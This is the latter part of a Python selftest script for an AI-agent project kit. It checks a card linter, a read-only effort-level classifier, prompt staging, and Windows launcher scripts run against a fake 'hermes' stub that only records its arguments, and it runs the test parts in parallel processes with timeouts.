    sp187 = importlib.util.spec_from_file_location("cardlint_s187", KIT / "payload/tools/cardlint.py"); m187 = importlib.util.module_from_spec(sp187); sp187.loader.exec_module(m187)   # fresh: m174._rm_tree is patched above
    with contextlib.redirect_stdout(buf187): m187.dry_run(c187, LP)   # no skip argument: the module default copies everything
    ev187b = (LP / ".hermes/plans/gate_output/T-051.dryrun.txt").read_text(encoding="utf-8").split("\n")
    check("d1 (S-187) aw.py dry-run: the scratch copy keeps .git (HAS-.git) and omits graphify-out, rtk and backups (NO-...); the real tree keeps all four files",
          rc187 == 0 and "    HAS-.git" in ev187 and all(("    NO-" + n) in ev187 for n in ("graphify-out", "rtk", ".hermes/plans/backups")) and all((LP / r).is_file() for r in (".git/s187.txt", "graphify-out/s187.txt", "rtk/s187.txt", ".hermes/plans/backups/s187.txt")), (rc187, ev187))
    check("d2 (S-187) cardlint.dry_run called without `skip` copies every directory (the skip set comes from aw.py by value, not from a second list in cardlint)",
          all(("    HAS-" + n) in ev187b for n in (".git", "graphify-out", "rtk", ".hermes/plans/backups")), ev187b)
    for rel187 in ("graphify-out", "rtk"): shutil.rmtree(LP / rel187, ignore_errors=True)
    (LP / ".hermes/plans/backups/s187.txt").unlink(missing_ok=True)
    (gd187 / "s187.txt").unlink(missing_ok=True); (shutil.rmtree(gd187, ignore_errors=True) if not had_git187 else None); c187.unlink(missing_ok=True); (LP / ".hermes/plans/gate_output/T-051.dryrun.txt").unlink(missing_ok=True)
    # the owner guide's step 1.8 (BLOCK 1) must be runnable exactly as START_BLOCKS writes it
    D = new_project(work, "dry")
    aw(D, "gate", "baseline")
    aw(D, "ratchet", "--raise", "3", "--i-am-architect")
    aw(D, "integrity", "--write-baseline", "--i-am-architect")
    b1 = (KIT / "payload/.hermes/plans/START_BLOCKS.md").read_text(encoding="utf-8").split("## BLOCK 1")[1].split("## BLOCK Q")[0]
    aw(D, "start", "T-DRY1")
    (D / "DRY_RUN.txt").write_text("dry run\n", encoding="utf-8", newline="")
    rc1, out1 = aw(D, "gate", "T-DRY1")
    rc2, out2 = aw(D, "audit", "T-DRY1", env={"OWNS": "DRY_RUN.txt"})
    rc3, out3 = aw(D, "gate", "pre-T-DRY2")
    rc4, out4 = sh([sys.executable, "-I", "-B", "tools/worker_report.py", "--ask", "pre-flight expected count=0 min=0, got count=3 min=3"], cwd=D)
    check("BLOCK 1 dry run: T-DRY1 passes and audits clean; T-DRY2's PRE-FLIGHT cannot match; --ask files Q-001",
          rc1 == 0 and rc2 == 0 and out2.strip().splitlines()[-1].startswith("AUDIT PASS") and "GATE OK count=3 min=3" in out3
          and "ASKED Q-001" in out4 and all(s in b1 for s in ("T-DRY1", "T-DRY2", "DRY_RUN.txt", "GATE OK count=0 min=0",
                                                              "worker_report.py --ask", "re_audit.sh T-DRY1", "STOPPED")),
          (out1[-120:], out2[-200:], out3[-80:], out4[-80:]))

    # the auto-start chain (new_project.cmd -> setup_project.py -> .hermes/START_PROMPT.md) had no check at all: the plan is staged by FILES
    S = work / "setup_d1"
    S.mkdir()
    rcS, outS = sh([sys.executable, "-B", str(KIT / "setup_project.py"), str(S), "setup_d1"], cwd=S)
    spp = S / ".hermes" / "START_PROMPT.md"
    spt = spp.read_text(encoding="utf-8") if spp.exists() else ""
    check("setup_project.py: START_PROMPT stages the plan by files (empty IDEA -> one question; no QUESTIONNAIRE -> STAGE 1 and STOP; plan only after AUTHOR_ANSWERS)",
          rcS == 0 and "DONE." in outS and "3. Otherwise plan in KIT MODE" not in spt
          and all(s in spt for s in ("ask the owner ONE question", "no QUESTIONNAIRE_*.md yet -> STAGE 1", "never edit IDEA.md. STOP",
                                     "-> STOP and list the open questions; do NOT edit QUESTIONNAIRE_*.md", "-> STAGE 2: plan in KIT MODE",
                                     "your own choices are INFERRED", "FIRST record the letters as typed", "(stage 2 only) Write the first cards",
                                     "in the language of the owner's sentences", "not of its template header",
                                     "4. (stage 2 only) EFFORT GATE, before ANY plan file or card", "double-click START_ARCHITECT.cmd again", "ladder: none < minimal < low < medium < high < xhigh < max < ultra", "type `/reasoning <level>` and then send `Session effort: <level>`", "A later owner message with a `Session effort:` line replaces")),
          (rcS, outS[-200:], spt[:160]))

    # ---- 2.8.0 effort ladder: tools/effort.py (read-only classifier of the project files) + START_ARCHITECT.cmd / START_WORKER.cmd (the only place the kit owns a launch)
    EFD = new_project(work, "effort")
    eff = lambda *a, p=EFD: sh([sys.executable, "-I", "-B", "tools/effort.py", *a], cwd=p)
    epl = EFD / ".hermes/plans"
    (epl / "cards").mkdir(parents=True, exist_ok=True)
    seen = set()   # every rule id the tool printed in the checks below: each must be in PLAYBOOK section 12

    def eline(*a, p=EFD):
        rc_, o_ = eff(*a, p=p)
        o_ = o_.strip()
        if o_.split()[1:3] in (["ultra", "architect"], ["ultra", "worker"], ["medium", "architect"], ["medium", "worker"], ["max", "architect"], ["max", "worker"]):
            seen.add(o_.split()[3])
        return rc_, o_

    def put(rel, text, mode="w"):
        with open(EFD / rel, mode, encoding="utf-8", newline="") as fh:
            fh.write(text)
    ROTE_BIG_STEPS = LINT_CARD_ROTE.replace("| 2 | `timeout --signal=KILL 30 bash -o pipefail -c 'python3 -c \"print(1)\" | tail -1'` | `1` |\n", "".join(f"| {i} | `echo {i}` | `{i}` |\n" for i in range(2, 12)))
    ROTE_BIG_BYTES = LINT_CARD_ROTE.replace("x = 1\nEOF", "x = 1\n" * 700 + "EOF")
    ROTE_BIG_OWNS = LINT_CARD_ROTE.replace("- src/a.py\n", "- src/a.py\n- src/b.py\n- src/c.py\n- src/d.py\n- src/e.py\n")
    st = [eline("stage")]
    put(".hermes/plans/AUTHOR_ANSWERS_2026-11-08.md", "answers\n")
    st.append(eline("stage"))
    put(".hermes/plans/cards/T-050.md", LINT_CARD_ROTE)
    st.append(eline("stage"))
    put(".hermes/plans/WORKLOG.md", "\n## T-050 | 2026-11-08T10:00:00+0200 | FAIL | probe\nfiles: none\nfor author/architect: Q-001\n", "a")
    put(".hermes/plans/QUESTIONS.md", "\n## Q-001 | 2026-11-08T10:00:01+0200 | OPEN\n> why?\n", "a")
    st.append(eline("stage"))
    put(".hermes/plans/QUESTIONS.md", "ANSWER Q-001 2026-11-08 fixed\n", "a")
    st.append(eline("stage"))
    put(".hermes/plans/cards/SPEC-050.md", LINT_CARD_SPEC)
    st.append(eline("stage"))
    want = [("medium", "E4"), ("ultra", "E2"), ("medium", "E4"), ("ultra", "E1"), ("medium", "E4"), ("ultra", "E3")]
    check("effort.py stage by the files: fresh E4 medium -> answers and no card E2 ultra -> a card E4 -> newest WORKLOG FAIL with its question open E1 ultra -> ANSWER line E4 -> open SPEC card E3 ultra",
          [(rc_ == 0 and o_.startswith(f"EFFORT {lv} architect {rl} ")) for (rc_, o_), (lv, rl) in zip(st, want)] == [True] * 6, st)
    for nm, body in (("T-051", ROTE_BIG_STEPS), ("T-052", ROTE_BIG_BYTES), ("T-053", ROTE_BIG_OWNS), ("T-055", LINT_CARD_ROTE),
                     ("T-054", LINT_CARD_ROTE.replace("Author decisions needed: none\n", "Author decisions needed: none\nSupersedes: T-050\n", 1))):
        put(f".hermes/plans/cards/{nm}.md", body)
    kenv = (EFD / "tools/kit.env").read_text(encoding="utf-8")
    cd = {c_: eline("card", c_) for c_ in ("T-055", "SPEC-050")}   # kit.env as shipped: EFFORT_WORKER=ultra
    put("tools/kit.env", kenv.replace("EFFORT_WORKER=ultra", "EFFORT_WORKER=auto"), "w")
    ca = {c_: eline("card", c_) for c_ in ("T-055", "SPEC-050", "T-051", "T-052", "T-053", "T-054", "T-050")}
    check("effort.py card: shipped kit.env = W5 ultra for every worker card, a SPEC card W1 ultra; EFFORT_WORKER=auto = W4 medium for a small card, W3 ultra on steps>=10, on fenced>=4000 B and on OWNS>=5, W2 ultra for a card that supersedes a FAILED one (or is one)",
          cd["T-055"][1].startswith("EFFORT ultra worker W5 ") and cd["SPEC-050"][1].startswith("EFFORT ultra worker W1 ")
          and ca["T-055"][1].startswith("EFFORT medium worker W4 ") and ca["SPEC-050"][1].startswith("EFFORT ultra worker W1 ")
          and all(ca[c_][1].startswith("EFFORT ultra worker W3 ") for c_ in ("T-051", "T-052", "T-053"))
          and all(ca[c_][1].startswith("EFFORT ultra worker W2 ") for c_ in ("T-054", "T-050")), (cd, ca))
    put("tools/kit.env", kenv.replace("EFFORT_DEFAULT=medium", "EFFORT_DEFAULT=high").replace("EFFORT_HARD=ultra", "EFFORT_HARD=max"), "w")
    ov = [eline("stage"), eline("card", "SPEC-050")]
    ovl = eff("stage", "--level")
    put("tools/kit.env", kenv.replace("EFFORT_DEFAULT=medium", "EFFORT_DEFAULT=turbo"), "w")
    bad_ = eline("stage")
    put("tools/kit.env", kenv.replace("EFFORT_DEFAULT=medium", "EFFORT_DEFAULT=ultra").replace("EFFORT_HARD=ultra", "EFFORT_HARD=low"), "w")
    bad2 = eline("stage")
    put("tools/kit.env", kenv, "w")
    check("effort.py levels come from tools/kit.env (EFFORT_DEFAULT=high, EFFORT_HARD=max -> E4 high, E3 max); a bad value or DEFAULT above HARD is ignored AND said; --level prints the level only",
          ov[0][1].startswith("EFFORT max architect E3 ") and ov[1][1].startswith("EFFORT max worker W1 ") and ovl == (0, "max\n")
          and bad_[1].startswith("EFFORT ultra architect E3 ") and "ignored" in bad_[1] and "EFFORT_DEFAULT=turbo" in bad_[1]
          and "ignored" in bad2[1] and "EFFORT_DEFAULT=ultra EFFORT_HARD=low" in bad2[1], (ov, ovl, bad_, bad2))
    for f_ in ("SPEC-050", "T-051", "T-052", "T-053", "T-054", "T-050"):    # leave ONE small open card, so the queue below is the only thing that matters
        (epl / "cards" / f"{f_}.md").unlink()
    qblock = "ROLE: [HERMES EXECUTION ENGINE]. Отговаряй на български.\nRun rows 1..2 of .hermes/plans/cards/QUEUE_2026-11-08.md in order.\nLast line: QUEUE DONE <n PASS> / <n FAIL> / <n STOP>"
    put(".hermes/plans/cards/T-051.md", ROTE_BIG_STEPS)
    put("tools/kit.env", kenv.replace("EFFORT_WORKER=ultra", "EFFORT_WORKER=auto"), "w")
    put(".hermes/plans/cards/QUEUE_2026-11-08.md", "# QUEUE 2026-11-08 - effort\nChain: base=3 | T-055:+0 T-051:+0 | final=3\n\n## START BLOCK (paste once)\n```\n" + qblock + "\n```\nReturn line.\n")
    snap_t = lambda: {x.relative_to(EFD).as_posix(): x.read_bytes() for x in EFD.rglob("*") if x.is_file() and ".git" not in x.parts}
    t_before = snap_t()
    q1 = eline("queue")
    q1l = eff("queue", "--level")
    t_after = snap_t()
    put(".hermes/plans/WORKLOG.md", "\n## T-051 | 2026-11-08T10:05:00+0200 | PASS | probe\nfiles: none\ndeviations: none\nfor author/architect: none\n", "a")
    q2 = eline("queue")
    blk = EFD / "worker_block.txt"
    rcb, ob = eff("block", "--out", str(blk))
    put(".hermes/plans/WORKLOG.md", "\n## T-055 | 2026-11-08T10:06:00+0200 | PASS | probe\nfiles: none\ndeviations: none\nfor author/architect: none\n", "a")
    q3 = eline("queue")
    q3l = eff("queue", "--level")
    rcn, on = eff("block", "--out", str(EFD / "never.txt"))
    check("effort.py queue: the hardest card of the newest queue that still has cards without a WORKLOG entry (W3 ultra, then W4 medium after T-051 has an entry), exit 3 + 'EFFORT none' when all have one (--level prints nothing), and it wrote nothing",
          q1[0] == 0 and q1[1].startswith("EFFORT ultra worker W3 queue QUEUE_2026-11-08.md, 2 card(s), hardest T-051") and q1l == (0, "ultra\n")
          and t_before == t_after and q2[1].startswith("EFFORT medium worker W4 queue QUEUE_2026-11-08.md, 1 card(s), hardest T-055")
          and q3[0] == 3 and q3[1].startswith("EFFORT none - QUEUE_2026-11-08.md: all 2 cards already have a WORKLOG entry") and q3l == (3, "\n"), (q1, q1l, q2, q3, q3l))
    check("effort.py block --out FILE writes exactly the START BLOCK of the queue (UTF-8, LF, Cyrillic intact) and nothing else; exit 3 when nothing is left to run",
          rcb == 0 and blk.is_file() and blk.read_bytes() == (qblock + "\n").encode("utf-8") and rcn == 3 and not (EFD / "never.txt").exists(), (rcb, ob, rcn, on))
    # S-82 (PLAN 57.3): kills a mismatch that exits 0 / prints no `not this tree` line / writes the out file; only `cd /d` or only plain `cd` matched; no normcase+normpath compare (case or `/` vs `\` -> false refusal); a relative or MSYS cd refused
    def bq(nm, cdl):
        qf, of = work / f"effort_fx_{nm}.md", work / f"effort_fx_{nm}.out"
        qf.write_text("# QUEUE fx\nChain: base=3 | T-055:+0 | final=3\n\n## START BLOCK (paste once)\n```\nROLE: x\nFirst: " + cdl + "; unset PYTHONPATH\nLast line: QUEUE DONE\n```\n", encoding="utf-8", newline="")
        r_ = eff("block", str(qf), "--out", str(of))
        return r_[0], r_[1].strip(), of.exists()
    ER = EFD.resolve()
    fa, fb = bq("foreign_a", 'cd "Z:/__foreign__/tree"'), bq("foreign_b", 'cd /d "Z:\\__foreign__\\tree"')
    check("effort.py block (S-82): a START BLOCK whose drive-letter cd (`cd \"..\"` and `cd /d \"..\"`) is another tree -> exit 3, the line `EFFORT none - <queue>: START BLOCK cd \"<path>\" is not this tree (<ROOT>)`, no out file",
          fa == (3, f'EFFORT none - effort_fx_foreign_a.md: START BLOCK cd "Z:/__foreign__/tree" is not this tree ({ER})', False)
          and fb == (3, f'EFFORT none - effort_fx_foreign_b.md: START BLOCK cd "Z:\\__foreign__\\tree" is not this tree ({ER})', False), (fa, fb))
    oa, ob2, oc = bq("own_a", f'cd "{ER.as_posix().upper()}"'), bq("own_b", f'cd /d "{str(ER).lower().replace(chr(92), "/")}/"'), bq("own_c", f'cd "{str(ER).swapcase()}"')
    check("effort.py block (S-82): this tree's own drive-letter cd in any spelling (upper/lower case, `/` or `\\`, trailing slash) is not refused: exit 0 and the out file written (a raw string compare refuses every project's worker)",
          all(x[0] == 0 and x[1].startswith("BLOCK ") and x[2] for x in (oa, ob2, oc)), (oa, ob2, oc))
    ra, rb, rc3 = bq("rel_a", 'cd "sub/dir"'), bq("rel_b", 'cd "/c/Users/__foreign__/tree"'), bq("rel_c", "cd <repo root>")
    check("effort.py block (S-82): a START BLOCK without a drive-letter cd (relative path, MSYS `/c/...` path, the template's `cd <repo root>`) behaves as before: exit 0 and the out file written",
          all(x[0] == 0 and x[1].startswith("BLOCK ") and x[2] for x in (ra, rb, rc3)), (ra, rb, rc3))
    put("tools/kit.env", kenv, "w")
    pb12 = (KIT / "payload/.hermes/plans/PLAYBOOK.md").read_text(encoding="utf-8").split("## 12.", 1)[-1]
    envk = (KIT / "payload/tools/kit.env").read_text(encoding="utf-8")
    want_ids = {"E1", "E2", "E3", "E4", "W1", "W2", "W3", "W4", "W5"}
    check("PLAYBOOK section 12 names every rule id effort.py printed above (E1-E4, W1-W5) and the shipped kit.env sets EFFORT_DEFAULT=medium, EFFORT_HARD=ultra, EFFORT_WORKER=ultra",
          seen == want_ids and all(re.search(rf"\b{r_}\b", pb12) for r_ in want_ids) and all(f"\n{k_}={v_}\n" in envk for k_, v_ in (("EFFORT_DEFAULT", "medium"), ("EFFORT_HARD", "ultra"), ("EFFORT_WORKER", "ultra"))),
          (sorted(seen), pb12[:80]))
    swl = S / "START_WORKER.cmd"
    check("effort.py installs as ENGINE (byte-identical to the payload) and setup_project.py puts START_WORKER.cmd next to START_ARCHITECT.cmd (byte-identical to the kit's launchers)",
          (EFD / "tools/effort.py").is_file() and (KIT / "payload/tools/effort.py").is_file() and (EFD / "tools/effort.py").read_bytes() == (KIT / "payload/tools/effort.py").read_bytes() and (S / "tools/effort.py").is_file()
          and swl.is_file() and (KIT / "start_worker.cmd").is_file() and swl.read_bytes() == (KIT / "start_worker.cmd").read_bytes() and (S / "START_ARCHITECT.cmd").read_bytes() == (KIT / "start_architect.cmd").read_bytes(), swl.is_file())
    # the launchers, run by the real cmd.exe with a fake `hermes` that records its arguments (no model, no network)
    fbin = work / "fakebin"
    fbin.mkdir(exist_ok=True)
    (fbin / "hermes.cmd").write_bytes(b'@echo off\r\n>"%AW_FAKE_OUT%" echo %*\r\n:loop\r\nif "%~1"=="" goto done\r\nif /i "%~1"=="--query-file" copy /y "%~2" "%AW_FAKE_OUT%.query" >nul\r\nshift\r\ngoto loop\r\n:done\r\n')
    path_ = str(fbin) + os.pathsep + str(Path(sys.executable).parent) + os.pathsep + os.environ.get("PATH", "")
    if os.name != "nt" or not (shutil.which("python", path=path_) or shutil.which("py", path=path_)):
        skip("START_ARCHITECT.cmd / START_WORKER.cmd with a fake hermes", "needs Windows cmd.exe and a `python` or `py` on PATH")
    else:
        LP2 = new_project(work, "launch")
        for nm_ in ("start_architect.cmd", "start_worker.cmd"):
            if (KIT / nm_).is_file():
                shutil.copy(KIT / nm_, LP2 / nm_.upper().replace(".CMD", ".cmd"))
        (LP2 / ".hermes/plans/cards").mkdir(parents=True, exist_ok=True)
        fout = work / "fake_out.txt"
        ltmp = work / "launcher_tmp"
        ltmp.mkdir(exist_ok=True)   # the launchers get their own TEMP: a temp file they leave behind is a finding, and the real %TEMP% stays clean

        def launch(name, extra=None):
            for f_ in (fout, Path(str(fout) + ".query")):
                if f_.exists():
                    f_.unlink()
            e_ = {k_: v_ for k_, v_ in os.environ.items() if not k_.startswith("AW_")}
            e_.update({"PATH": path_, "AW_FAKE_OUT": str(fout), "TEMP": str(ltmp), "TMP": str(ltmp)})
            e_.update(extra or {})
            e_["NODEFAULTCURRENTDIRECTORYINEXEPATH"] = "1"
            r_ = subprocess.run(["cmd", "/c", str(LP2 / name)], cwd=str(LP2), env=e_, stdin=subprocess.DEVNULL, capture_output=True, text=True, encoding="utf-8", errors="replace", timeout=120)
            q_ = Path(str(fout) + ".query")
            return (fout.read_text(encoding="utf-8", errors="replace").strip() if fout.exists() else None,
                    q_.read_text(encoding="utf-8", errors="replace").replace("\r\n", "\n").strip() if q_.exists() else None, (r_.stdout + r_.stderr))
        a1 = launch("START_ARCHITECT.cmd")[0]
        (LP2 / ".hermes/plans/AUTHOR_ANSWERS_2026-11-08.md").write_text("answers\n", encoding="utf-8", newline="")
        a2 = launch("START_ARCHITECT.cmd")[0]
        a3 = launch("START_ARCHITECT.cmd", {"AW_ARCH_EFFORT": "high"})[0]
        if (LP2 / "tools/effort.py").is_file():
            (LP2 / "tools/effort.py").rename(LP2 / "tools/effort.py.off")
        a4 = launch("START_ARCHITECT.cmd")[0]
        if (LP2 / "tools/effort.py.off").is_file():
            (LP2 / "tools/effort.py.off").rename(LP2 / "tools/effort.py")
        check("START_ARCHITECT.cmd (real cmd.exe, fake hermes): `chat --reasoning medium` + 'Session effort: medium.' on a fresh project, ultra once the answers are recorded, AW_ARCH_EFFORT wins, no tools\\effort.py = no flag and the first task unchanged",
              a1 and a2 and a3 and a4 and " chat --reasoning medium --in " in a1 and a1.endswith('do what it says. Session effort: medium."')
              and " chat --reasoning ultra --in " in a2 and a2.endswith('Session effort: ultra."') and " chat --reasoning high --in " in a3
              and "--reasoning" not in a4 and "Session effort" not in a4 and a4.endswith('do what it says."') and a1.startswith("-p architect -m claude-sonnet-5-6 --provider anthropic chat"), (a1, a2, a3, a4))
        put_l = lambda rel, text, mode="w": open(LP2 / rel, mode, encoding="utf-8", newline="").write(text)
        kenv1 = (LP2 / "tools/kit.env").read_text(encoding="utf-8")
        put_l("tools/kit.env", re.sub(r"(?m)^PROFILE_CARDS=.*$", "PROFILE_CARDS=my-cards", kenv1))
        a5 = launch("START_ARCHITECT.cmd")[0]
        a6 = launch("START_ARCHITECT.cmd", {"AW_ARCH_PROFILE": "env-cards"})[0]
        put_l("tools/kit.env", kenv1)
        check("o7 START_ARCHITECT.cmd takes its profile from tools/kit.env PROFILE_CARDS; AW_ARCH_PROFILE wins over it",
              (a5 or "").startswith("-p my-cards -m ") and (a6 or "").startswith("-p env-cards -m "), (a5, a6))
        put_l(".hermes/plans/cards/T-050.md", LINT_CARD_ROTE)
        put_l(".hermes/plans/cards/QUEUE_2026-11-08.md", "# QUEUE 2026-11-08 - launch\nChain: base=3 | T-050:+0 | final=3\n\n## START BLOCK (paste once)\n```\n" + qblock + "\n```\nReturn line.\n")
        w1 = launch("START_WORKER.cmd")
        kenv2 = (LP2 / "tools/kit.env").read_text(encoding="utf-8")
        put_l("tools/kit.env", kenv2.replace("EFFORT_WORKER=ultra", "EFFORT_WORKER=auto"))
        w2 = launch("START_WORKER.cmd")[0]
        w3 = launch("START_WORKER.cmd", {"AW_WORKER_EFFORT": "high", "AW_WORKER_PROFILE": "other-worker"})[0]
        kenv3 = (LP2 / "tools/kit.env").read_text(encoding="utf-8")
        put_l("tools/kit.env", re.sub(r"(?m)^PROFILE_WORKER=.*$", "PROFILE_WORKER=my-worker", kenv3))
        w4 = launch("START_WORKER.cmd")[0]
        put_l("tools/kit.env", kenv3)
        check("o8 START_WORKER.cmd takes its profile from tools/kit.env PROFILE_WORKER", (w4 or "").startswith("-p my-worker chat"), w4)
        put_l(".hermes/plans/WORKLOG.md", "\n## T-050 | 2026-11-08T10:00:00+0200 | PASS | probe\nfiles: none\n", "a")
        w4 = launch("START_WORKER.cmd")
        check("START_WORKER.cmd (real cmd.exe, fake hermes.cmd): `-p worker chat --reasoning ultra` and the query file is exactly the START BLOCK; EFFORT_WORKER=auto = medium; env overrides win; no open queue = no hermes call and the reason on screen; the temp file is deleted after the run (hermes called with `call`, so control comes back even when it is a .cmd)",
              w1[0] and w1[0].startswith("-p worker chat --reasoning ultra --in ") and w1[1] == qblock and w2 and " chat --reasoning medium --in " in w2
              and w3 and w3.startswith("-p other-worker chat --reasoning high --in ")
              and w4[0] is None and "all 1 cards already have a WORKLOG entry" in w4[2] and not list(ltmp.glob("aw_worker_*")), (w1, w2, w3, w4, sorted(p_.name for p_ in ltmp.iterdir())))


def section_progress(work: Path):
    # flow.py progress (2.9.14): percent from flow.py, history under HOME, the project stays untouched
    with tempfile.TemporaryDirectory() as td:
        pg, home = Path(td) / "p", Path(td) / "home"
        shutil.copytree(KIT / "payload/tools", pg / "tools")
        (pg / ".hermes/plans").mkdir(parents=True)
        home.mkdir()
        env = dict(os.environ, HOME=str(home), USERPROFILE=str(home))
        def prog():
            r = subprocess.run([sys.executable, "-I", "-B", str(pg / "tools/flow.py"), "progress"], cwd=pg, env=env,
                               capture_output=True, text=True, encoding="utf-8", errors="replace")
            return r.returncode, r.stdout + r.stderr
        rc, o = prog()
        check("pg1 flow.py progress: no STEPS.md says so instead of inventing a percent", rc == 0 and "няма STEPS.md" in o, (rc, o[-300:]))
        (pg / ".hermes/plans/STEPS.md").write_text("| step | date | event | module | evidence |\n|---|---|---|---|---|\n"
            "| S-01 | 2026-01-01 | ACCEPTED | - | x |\n| S-02 | 2026-01-01 | PLANNED | - | x |\n", encoding="utf-8")
        before = sorted(str(p) for p in pg.rglob("*"))
        rc, o = prog()
        check("pg2 flow.py progress: 1 of 2 steps is 50%, and with no session logs hours are 'little data'",
              rc == 0 and "1 от 2 стъпки" in o and "50.0%" in o and "малко данни" in o, (rc, o[-300:]))
        check("pg3 flow.py progress: writes its history under HOME and nothing in the project",
              (home / ".dsh/aw-kit/progress_history.json").is_file() and sorted(str(p) for p in pg.rglob("*")) == before)


def rm_scratch(path) -> None:
    """Best effort, never changes the verdict. Clears the read-only bit first: a copy of a folder that holds desktop.ini keeps it on Windows."""
    def fix(fn, p, *_):
        os.chmod(p, 0o700)
        fn(p)
    try:
        shutil.rmtree(path, **{"onexc" if sys.version_info >= (3, 12) else "onerror": fix})
    except Exception:
        pass


def finish(t0: float, scratch=None) -> int:
    print(f"\nSELFTEST {'PASS' if not fails else 'FAIL'}  failures={len(fails)}  checks={len(checks)}  skipped={len(skips)}  "
          f"seconds={time.time() - t0:.1f}")
    if skips:
        print("SKIPPED (UNMEASURED, not failures): " + "; ".join(skips))
    if scratch is not None and not fails:   # a PASS leaves nothing in %TEMP% (about 2.7 MB a run); a FAIL keeps the dir to read
        rm_scratch(scratch)
    return 1 if fails else 0


# ---- S-283: every part runs in its own process, with its own work folder and temp folder
PARTS = ("main", "gaps", "gaps2", "gaps3", "gaps_mod1", "gaps_mod2", "gaps4", "gaps5", "gaps_mod3", "shape", "upgrade", "learn",
         "release", "flow", "forecast", "lint_git", "ids", "audit_rerun", "engine", "lint", "roles", "install", "dsh", "stuck",
         "portable", "progress")   # section_<name>; printed in this order
SLOW_FIRST = ("main", "audit_rerun", "upgrade", "release", "forecast", "gaps", "gaps2")   # started first: no long part runs alone at the end
DEFAULT_JOBS = 4   # measured 2026-12-26, 20 processors: 1 -> 326 s, 4 -> 128 s, 6 -> 131 s, 8 -> 138 s
PART_TIMEOUT = 600   # seconds for one part


def kill_tree(p):
    if os.name == "nt":
        subprocess.run(["taskkill", "/F", "/T", "/PID", str(p.pid)], capture_output=True)
    else:
        try:
            os.killpg(p.pid, signal.SIGKILL)
        except OSError:
            pass
    p.kill()


def run_part(name: str, number: int, work: Path, live: set):
    """One part in a child process. -> (its stdout, its stderr, its result or None, why there is no result)."""
    pw, tmp = work / f"{number:02d}", work / f"t{number:02d}"
    res, out, err = (work / f"{number:02d}.{x}" for x in ("json", "out", "err"))
    pw.mkdir(exist_ok=True)
    tmp.mkdir(exist_ok=True)      # tempfile falls back to the shared folder when TEMP does not exist
    res.unlink(missing_ok=True)   # a workdir used before: an old result must not stand for this run
    flags = ["-B"] + (["-I"] if sys.flags.isolated else []) + (["-X", "utf8"] if sys.flags.utf8_mode else [])
    env = dict(os.environ, TEMP=str(tmp), TMP=str(tmp), TMPDIR=str(tmp))
    why, data = "", None
    with out.open("wb") as o, err.open("wb") as e:   # files, not pipes: a left-over grandchild cannot hang the timeout
        p = subprocess.Popen([sys.executable, *flags, str(Path(__file__).resolve()), "--part", name, str(pw), str(res)],
                             stdout=o, stderr=e, env=env, start_new_session=os.name != "nt")
        live.add(p)
        try:
            rc = p.wait(PART_TIMEOUT)
            if rc != 0:
                why = f"exit code {rc}, no summary of its own"
        except subprocess.TimeoutExpired:
            kill_tree(p)
            p.wait()
            why = f"timeout after {PART_TIMEOUT} s"
        finally:
            live.discard(p)
    if not why:
        try:
            data = json.loads(res.read_text(encoding="utf-8"))
            if data["part"] != name or not all(isinstance(data[k], list) for k in ("checks", "fails", "skips")):
                raise ValueError("not the result of this part")
            if not data["checks"] and not data["skips"]:
                why = "ran no case"
        except (OSError, ValueError, KeyError, TypeError) as x:
            why = f"ended without its own summary ({type(x).__name__})"
    return out.read_text(encoding="utf-8", errors="replace"), err.read_text(encoding="utf-8", errors="replace"), data, why


def run_parts(work: Path, jobs: int):
    """Run PARTS, at most `jobs` at once; print each part in one piece and add its cases to checks, fails and skips."""
    live, futures = set(), {}
    pool = ThreadPoolExecutor(max_workers=jobs)
    order = list(PARTS) if jobs == 1 else sorted(PARTS, key=lambda n: SLOW_FIRST.index(n) if n in SLOW_FIRST else len(SLOW_FIRST))
    try:
        for name in order:
            futures[name] = pool.submit(run_part, name, PARTS.index(name), work, live)
        for name in PARTS:
            try:
                out, err, data, why = futures[name].result()
            except Exception as x:
                out, err, data, why = "", "", None, f"did not run: {type(x).__name__}: {x}"
            sys.stdout.write(out if not out or out.endswith("\n") else out + "\n")
            sys.stdout.flush()
            sys.stderr.write(err)
            sys.stderr.flush()
            if why:   # not `FAIL ...`: dev/mutation_probe.py counts such a line as a case that went red, and this part has crashed
                print(f"PART-FAIL {name}  <- {why}", flush=True)
                checks.append(f"part {name}")
                fails.append(f"part {name}")
            else:
                checks.extend(data["checks"])
                fails.extend(data["fails"])
                skips.extend(data["skips"])
    finally:
        for f in futures.values():
            f.cancel()
        for p in list(live):
            kill_tree(p)
        pool.shutdown()


def run_child(name: str, work: Path, result: Path) -> int:
    sys.argv = sys.argv[:1]   # in-process code of a case sees no option of ours
    for stream in (sys.stdout, sys.stderr):
        stream.reconfigure(encoding="utf-8", errors="backslashreplace", line_buffering=True)   # a crash keeps the lines so far
    isolate_home(work)
    globals()["section_" + name](work)
    result.write_text(json.dumps({"part": name, "checks": checks, "fails": fails, "skips": skips}), encoding="utf-8")
    return 0


def main() -> int:
    t0 = time.time()
    if sys.argv[1:2] == ["--part"]:
        return run_child(sys.argv[2], Path(sys.argv[3]), Path(sys.argv[4]))
    sys.stdout.reconfigure(errors="backslashreplace")
    args, jobs = sys.argv[1:], min(DEFAULT_JOBS, os.cpu_count() or 1)
    for i, a in enumerate(args):
        if a == "--jobs" or a.startswith("--jobs="):
            value, used = (args[i + 1] if i + 1 < len(args) else "", 2) if a == "--jobs" else (a[7:], 1)
            if not re.fullmatch("[1-9][0-9]*", value):
                print("usage: selftest.py [--jobs N] [workdir] | selftest.py --lint-only   (N = 1 or more)")
                return 2
            jobs = int(value)
            del args[i:i + used]
            break
    given = bool(args) and not args[0].startswith("-")
    work = Path(args[0]).resolve() if given else Path(tempfile.mkdtemp(prefix="awkit_selftest_")).resolve()  # resolve: an 8.3 TEMP (RUNNER~1) breaks a194/l15c
    scratch = None if given else work   # only a dir this run made is this run's to remove
    work.mkdir(parents=True, exist_ok=True)
    print(f"awkit selftest | kit={KIT} | python={sys.version.split()[0]} | bash={BASH or 'NONE'} | work={work}", flush=True)
    if "--lint-only" in args:
        section_lint(work)
        return finish(t0, scratch)
    own = work / "t"   # AUD-217: nothing of this run stays in the shared temp folder, so two runs at once do not see each other
    own.mkdir(exist_ok=True)
    os.environ.update(TEMP=str(own), TMP=str(own), TMPDIR=str(own))
    tempfile.tempdir = None
    run_parts(work, jobs)
    # ---- every pristine check must still exist (allowing a documented rename)
    missing = [n for n in PRISTINE_NAMES if n not in checks and n not in skips]
    check("all 34 pristine checks still exist", not missing, missing)
    return finish(t0, scratch)


if __name__ == "__main__":
    sys.exit(main())
